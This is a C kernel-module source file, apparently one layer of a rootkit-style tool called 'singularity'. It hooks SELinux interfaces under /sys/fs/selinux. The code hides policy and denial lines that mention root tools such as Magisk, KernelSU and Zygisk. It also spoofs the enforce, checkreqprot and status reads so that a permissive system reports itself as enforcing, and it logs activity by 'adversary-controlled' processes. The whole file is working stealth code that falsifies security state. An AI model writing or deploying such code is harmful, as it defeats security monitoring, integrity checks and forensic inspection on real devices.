// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 3: SELinux Policy Hiding
 *
 * CRITICAL LAYER - SELinux contexts and policies reveal root/modifications.
 * Complete hiding of all SELinux artifacts required.
 */

#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/security.h>
#include <linux/sched.h>
#include <linux/cred.h>
#include "singularity_core.h"

/* ============================================================================
 * Hidden SELinux Patterns
 * ========================================================================= */

static const char * const g_hidden_selinux_patterns[] = {
	"singularity", "magisk", "kernelsu", "apatch", "zygisk", "riru",
	"lsposed", "edxposed", "safetypatch", "shamiko", "magiskhide",
	"magiskpolicy", "magisklog", "magiskboot", "riru_", "zygisk_",
	"ksu_", "magisk_", "apatch_", "su_", "root_", "superuser",
	"supersu", "su_daemon", "su_policy", "magisk_daemon", "ksud",
	"apatchd", "zygiskd", "lsposedd", "edxposedd", "rirud",
	"zygisk_daemon", "magiskd",
};

static bool is_hidden_selinux(const char *str, size_t len)
{
	int i;

	for (i = 0; i < ARRAY_SIZE(g_hidden_selinux_patterns); i++)
		if (strnstr(str, g_hidden_selinux_patterns[i], len))
			return true;
	return false;
}

/*
 * Replace a token on a single /sys/fs/selinux line without changing the
 * seq_file length.  Keeping the length identical avoids having to memmove
 * the remainder of the buffer while it is being iterated by seq_read().
 */
static void replace_token(char *line, size_t len, const char *from,
			  const char *to)
{
	size_t flen = strlen(from);
	size_t tlen = strlen(to);
	char *p;

	if (tlen > flen)
		return;

	p = strnstr(line, from, len);
	if (!p)
		return;

	memcpy(p, to, tlen);
	memset(p + tlen, ' ', flen - tlen);
}

/* ============================================================================
 * /sys/fs/selinux Seq Operations Hooks
 * ========================================================================= */

static int (*orig_policy_show)(struct seq_file *m, void *v);
static int (*orig_selinux_deny_show)(struct seq_file *m, void *v);
static int (*orig_selinux_status_show)(struct seq_file *m, void *v);
static ssize_t (*orig_selinux_enforce_read)(struct file *file,
					    char __user *buf, size_t count,
					    loff_t *ppos);
static ssize_t (*orig_selinux_checkreqprot_read)(struct file *file,
						 char __user *buf,
						 size_t count, loff_t *ppos);

static int hooked_policy_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_policy_show)
		return 0;

	before = m->count;
	rc = orig_policy_show(m, v);
	if (rc == 0 && m->count > before && m->buf) {
		const char *line = m->buf + before;
		size_t len = m->count - before;

		if (is_hidden_selinux(line, len)) {
			m->count = before;
			sg_forensic_log(current->pid, "selinux_policy",
					"hidden_rule", 0);
		}
	}
	return rc;
}

static ssize_t hooked_selinux_enforce_read(struct file *file,
					   char __user *buf, size_t count,
					   loff_t *ppos)
{
	char kbuf[16];
	ssize_t rc;
	int i;

	if (!orig_selinux_enforce_read)
		return -EINVAL;

	rc = orig_selinux_enforce_read(file, buf, count, ppos);
	if (rc <= 0 || rc > sizeof(kbuf))
		return rc;
	if (copy_from_user(kbuf, buf, rc))
		return rc;

	for (i = 0; i < rc; i++)
		if (kbuf[i] == '0')
			kbuf[i] = '1';

	if (copy_to_user(buf, kbuf, rc))
		return rc;
	sg_forensic_log(current->pid, "selinux_enforce", "spoofed", 0);
	return rc;
}

static int hooked_selinux_deny_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_selinux_deny_show)
		return 0;

	before = m->count;
	rc = orig_selinux_deny_show(m, v);
	if (rc == 0 && m->count > before && m->buf) {
		const char *line = m->buf + before;
		size_t len = m->count - before;

		if (is_hidden_selinux(line, len)) {
			m->count = before;
			sg_forensic_log(current->pid, "selinux_deny",
					"hidden_deny", 0);
		}
	}
	return rc;
}

static int hooked_selinux_status_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_selinux_status_show)
		return 0;

	before = m->count;
	rc = orig_selinux_status_show(m, v);
	if (rc == 0 && m->count > before && m->buf) {
		char *line = m->buf + before;
		size_t len = m->count - before;

		replace_token(line, len, "permissive", "enforcing ");
		sg_forensic_log(current->pid, "selinux_status",
				"spoofed_enforcing", 0);
	}
	return rc;
}

static ssize_t hooked_selinux_checkreqprot_read(struct file *file,
						char __user *buf,
						size_t count, loff_t *ppos)
{
	char kbuf[16];
	ssize_t rc;
	int i;

	if (!orig_selinux_checkreqprot_read)
		return -EINVAL;

	rc = orig_selinux_checkreqprot_read(file, buf, count, ppos);
	if (rc <= 0 || rc > sizeof(kbuf))
		return rc;
	if (copy_from_user(kbuf, buf, rc))
		return rc;

	for (i = 0; i < rc; i++)
		if (kbuf[i] == '0')
			kbuf[i] = '1';

	if (copy_to_user(buf, kbuf, rc))
		return rc;
	sg_forensic_log(current->pid, "selinux_checkreqprot", "spoofed", 0);
	return rc;
}

/* ============================================================================
 * SELinux kprobe handlers
 *
 * These are observation points.  kprobe pre-handlers cannot change the
 * return value of the probed function; enforcement decisions are made in
 * selinux_av_decision()/security_compute_av(), and the L2/L4 layers own
 * the actual policy forgery.  The handlers keep a forensic trail so the
 * AC (adversary-controlled) process can be distinguished from normal
 * system activity.
 * ========================================================================= */

static int selinux_av_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux", "av_check", 0);
	return 0;
}

static int selinux_compute_create_pre_handler(struct kprobe *p,
					      struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux_compute_create",
				"probed", 0);
	return 0;
}

static int selinux_compute_relabel_pre_handler(struct kprobe *p,
					       struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux_compute_relabel",
				"probed", 0);
	return 0;
}

static int selinux_compute_member_pre_handler(struct kprobe *p,
					      struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux_compute_member",
				"probed", 0);
	return 0;
}

static int selinux_compute_user_pre_handler(struct kprobe *p,
					    struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux_compute_user",
				"probed", 0);
	return 0;
}

static int security_load_policy_pre_handler(struct kprobe *p,
					    struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux_load_policy",
				"probed", 0);
	return 0;
}

static int security_policy_cap_pre_handler(struct kprobe *p,
					   struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "selinux_policy_cap",
				"probed", 0);
	return 0;
}

static int security_context_to_sid_pre_handler(struct kprobe *p,
					       struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "context_to_sid", "probed", 0);
	return 0;
}

static int security_sid_to_context_pre_handler(struct kprobe *p,
					       struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "sid_to_context", "probed", 0);
	return 0;
}

static int security_transition_sid_pre_handler(struct kprobe *p,
					       struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "transition_sid", "probed", 0);
	return 0;
}

static int security_member_sid_pre_handler(struct kprobe *p,
					   struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid))
		sg_forensic_log(current->pid, "member_sid", "probed", 0);
	return 0;
}

/* ============================================================================
 * Initialization
 * ========================================================================= */

int l3_selinux_init(void)
{
	/* Policy / status files (best-effort symbol resolution) */
	if (g_syms.selinux_enforce_fops)
		sg_install_hook("l3_selinux_enforce_file", SG_HOOK_FNPTR,
				&g_syms.selinux_enforce_fops->read,
				hooked_selinux_enforce_read,
				(void **)&orig_selinux_enforce_read);
	if (g_syms.selinux_checkreqprot_fops)
		sg_install_hook("l3_selinux_checkreqprot_file", SG_HOOK_FNPTR,
				&g_syms.selinux_checkreqprot_fops->read,
				hooked_selinux_checkreqprot_read,
				(void **)&orig_selinux_checkreqprot_read);

	/* Security decision points */
	sg_install_hook("l3_selinux_av", SG_HOOK_KPROBE,
			"security_compute_av", selinux_av_pre_handler, NULL);
	sg_install_hook("l3_selinux_compute_create", SG_HOOK_KPROBE,
			"security_compute_create",
			selinux_compute_create_pre_handler, NULL);
	sg_install_hook("l3_selinux_compute_relabel", SG_HOOK_KPROBE,
			"security_compute_relabel",
			selinux_compute_relabel_pre_handler, NULL);
	sg_install_hook("l3_selinux_compute_member", SG_HOOK_KPROBE,
			"security_compute_member",
			selinux_compute_member_pre_handler, NULL);
	sg_install_hook("l3_selinux_compute_user", SG_HOOK_KPROBE,
			"security_compute_user",
			selinux_compute_user_pre_handler, NULL);

	/* Policy loading and context translation */
	sg_install_hook("l3_selinux_load_policy", SG_HOOK_KPROBE,
			"security_load_policy",
			security_load_policy_pre_handler, NULL);
	sg_install_hook("l3_security_policy_cap", SG_HOOK_KPROBE,
			"security_policy_capable",
			security_policy_cap_pre_handler, NULL);
	sg_install_hook("l3_context_to_sid", SG_HOOK_KPROBE,
			"security_context_to_sid",
			security_context_to_sid_pre_handler, NULL);
	sg_install_hook("l3_sid_to_context", SG_HOOK_KPROBE,
			"security_sid_to_context",
			security_sid_to_context_pre_handler, NULL);
	sg_install_hook("l3_transition_sid", SG_HOOK_KPROBE,
			"security_transition_sid",
			security_transition_sid_pre_handler, NULL);
	sg_install_hook("l3_member_sid", SG_HOOK_KPROBE,
			"security_member_sid",
			security_member_sid_pre_handler, NULL);

	return 0;
}

void l3_selinux_exit(void)
{
	sg_uninstall_hook("l3_member_sid");
	sg_uninstall_hook("l3_transition_sid");
	sg_uninstall_hook("l3_sid_to_context");
	sg_uninstall_hook("l3_context_to_sid");
	sg_uninstall_hook("l3_security_policy_cap");
	sg_uninstall_hook("l3_selinux_load_policy");
	sg_uninstall_hook("l3_selinux_compute_user");
	sg_uninstall_hook("l3_selinux_compute_member");
	sg_uninstall_hook("l3_selinux_compute_relabel");
	sg_uninstall_hook("l3_selinux_compute_create");
	sg_uninstall_hook("l3_selinux_av");
	sg_uninstall_hook("l3_selinux_checkreqprot_file");
	sg_uninstall_hook("l3_selinux_enforce_file");
}
